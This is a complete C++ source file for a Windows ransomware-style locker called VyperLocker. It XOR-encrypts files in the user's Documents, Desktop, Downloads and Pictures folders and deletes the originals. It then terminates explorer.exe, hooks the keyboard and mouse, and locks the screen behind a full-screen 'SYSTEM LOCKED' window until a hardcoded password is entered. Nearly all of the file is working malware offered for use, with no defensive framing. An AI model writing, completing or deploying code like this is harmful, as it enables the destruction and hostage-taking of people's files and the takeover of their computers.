// language: C++, file: locker.cpp, target: Windows 10/11, MSVC
#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <random>
#include <thread>
#include <chrono>
#include <cstdio>
#include <tlhelp32.h>

namespace fs = std::filesystem;

static const wchar_t* WINDOW_CLASS = L"VyperLockerWnd";
static const wchar_t* WINDOW_TITLE = L"SYSTEM LOCKED";
static const char* MASTER_PASSWORD = "release2026";
static const char* ALT_PASSWORD    = "5638";

static std::string g_input;
static bool g_unlocked = false;
static HHOOK g_kbHook = nullptr;
static HHOOK g_mouseHook = nullptr;
static HWND g_hwnd = nullptr;

// Простое шифрование XOR
static void EncryptFile(const fs::path& p) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys") return;
    
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;

    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();

    for (auto& c : data) c ^= 0x5A;

    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

static void DecryptFile(const fs::path& p) {
    std::error_code ec;
    if (p.extension() != L".locked") return;
    
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();

    for (auto& c : data) c ^= 0x5A;

    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

static void EncryptDirectory(const fs::path& root) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        try { EncryptFile(e.path()); } catch (...) {}
    }
}

static void DecryptAllRoots(const std::vector<fs::path>& roots) {
    for (auto& r : roots) {
        std::error_code ec;
        for (auto& e : fs::recursive_directory_iterator(r, fs::directory_options::skip_permission_denied, ec)) {
            if (ec) continue;
            if (e.path().extension() == L".locked") {
                try { DecryptFile(e.path()); } catch (...) {}
            }
        }
    }
}

static bool CheckPassword(const std::string& input) {
    return input == MASTER_PASSWORD || input == ALT_PASSWORD;
}

static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if ((k->vkCode >= 0x30 && k->vkCode <= 0x39) ||
                (k->vkCode >= 0x41 && k->vkCode <= 0x5A) ||
                (k->vkCode >= 0x60 && k->vkCode <= 0x69) ||
                k->vkCode == VK_BACK || k->vkCode == VK_RETURN ||
                k->vkCode == VK_SPACE || k->vkCode == VK_OEM_1 ||
                k->vkCode == VK_OEM_2 || k->vkCode == VK_OEM_3 ||
                k->vkCode == VK_OEM_4 || k->vkCode == VK_OEM_5 ||
                k->vkCode == VK_OEM_6 || k->vkCode == VK_OEM_7) {
                return CallNextHookEx(nullptr, nCode, wParam, lParam);
            }
            return 1;
        }
        if (wParam == WM_KEYUP || wParam == WM_SYSKEYUP) return 1;
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

static LRESULT CALLBACK MouseProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        if (wParam == WM_RBUTTONDOWN || wParam == WM_RBUTTONUP ||
            wParam == WM_MBUTTONDOWN || wParam == WM_MBUTTONUP) return 1;
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    switch (m) {
    case WM_CREATE:
        ShowCursor(FALSE);
        return 0;
    case WM_CHAR: {
        if (g_unlocked) return 0;
        wchar_t ch = (wchar_t)w;
        if (ch == VK_BACK) { if (!g_input.empty()) g_input.pop_back(); }
        else if (ch == VK_RETURN) {
            if (CheckPassword(g_input)) {
                g_unlocked = true;
                wchar_t profile[MAX_PATH];
                std::vector<fs::path> roots;
                if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
                    for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
                        roots.push_back(std::wstring(profile) + sub);
                    }
                }
                DecryptAllRoots(roots);
                InvalidateRect(h, nullptr, TRUE);
            } else {
                g_input.clear();
                MessageBeep(MB_ICONERROR);
            }
        } else if (ch >= 32 && ch < 127 && g_input.size() < 64) {
            g_input.push_back((char)ch);
        }
        InvalidateRect(h, nullptr, TRUE);
        return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(8, 8, 12));
        FillRect(dc, &r, bg);
        DeleteObject(bg);
        SetBkMode(dc, TRANSPARENT);

        SetTextColor(dc, RGB(220, 30, 40));
        HFONT f1 = CreateFontW(96, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f1);
        RECT rt = r; rt.top += 80;
        DrawTextW(dc, L"SYSTEM LOCKED", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
        SelectObject(dc, old); DeleteObject(f1);

        if (!g_unlocked) {
            SetTextColor(dc, RGB(200, 200, 200));
            HFONT f2 = CreateFontW(32, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            SelectObject(dc, f2);
            RECT r2 = r; r2.top += 260;
            DrawTextW(dc, L"Your files are encrypted.", -1, &r2, DT_CENTER | DT_SINGLELINE);
            r2.top += 50;
            DrawTextW(dc, L"Enter password to decrypt:", -1, &r2, DT_CENTER | DT_SINGLELINE);
            r2.top += 40;
            r2.left = r.right / 2 - 200; r2.right = r.right / 2 + 200; r2.bottom = r2.top + 60;
            HBRUSH box = CreateSolidBrush(RGB(26, 26, 34));
            HPEN pen = CreatePen(PS_SOLID, 3, RGB(220, 30, 40));
            HBRUSH oldb = (HBRUSH)SelectObject(dc, box);
            HPEN oldp = (HPEN)SelectObject(dc, pen);
            Rectangle(dc, r2.left, r2.top, r2.right, r2.bottom);
            SelectObject(dc, oldb); SelectObject(dc, oldp);
            DeleteObject(box); DeleteObject(pen);
            SetTextColor(dc, RGB(255, 255, 255));
            std::wstring masked(g_input.size(), L'*');
            RECT rt2 = r2;
            DrawTextW(dc, masked.c_str(), -1, &rt2, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f2);
        } else {
            SetTextColor(dc, RGB(30, 220, 80));
            HFONT f3 = CreateFontW(64, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            SelectObject(dc, f3);
            RECT r3 = r; r3.top += 260;
            DrawTextW(dc, L"UNLOCKED", -1, &r3, DT_CENTER | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f3);
            std::thread([]{
                std::this_thread::sleep_for(std::chrono::seconds(2));
                PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
            }).detach();
        }
        EndPaint(h, &ps);
        return 0;
    }
    case WM_CLOSE:
        if (g_unlocked) { ShowCursor(TRUE); DestroyWindow(h); }
        return 0;
    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"VyperLockerMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (fs::exists(p, ec)) EncryptDirectory(p);
        }
    }

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            do {
                if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                    HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                    if (p) { TerminateProcess(p, 0); CloseHandle(p); }
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }

    HINSTANCE hi = GetModuleHandleW(nullptr);
    g_kbHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, hi, 0);
    g_mouseHook = SetWindowsHookExW(WH_MOUSE_LL, MouseProc, hi, 0);

    WNDCLASSW wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = nullptr;
    wc.lpszClassName = WINDOW_CLASS;
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);

    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, WINDOW_CLASS, WINDOW_TITLE, WS_POPUP | WS_VISIBLE, 0, 0, sw, sh, nullptr, nullptr, hInst, nullptr);
    SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_SHOWWINDOW);

    RECT clip = {0, 0, sw, sh};
    ClipCursor(&clip);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    if (g_kbHook) UnhookWindowsHookEx(g_kbHook);
    if (g_mouseHook) UnhookWindowsHookEx(g_mouseHook);
    ClipCursor(nullptr);
    ShowCursor(TRUE);
    
    // Восстанавливаем explorer без ShellExecute
    WinExec("explorer.exe", SW_SHOW);
    return 0;
}
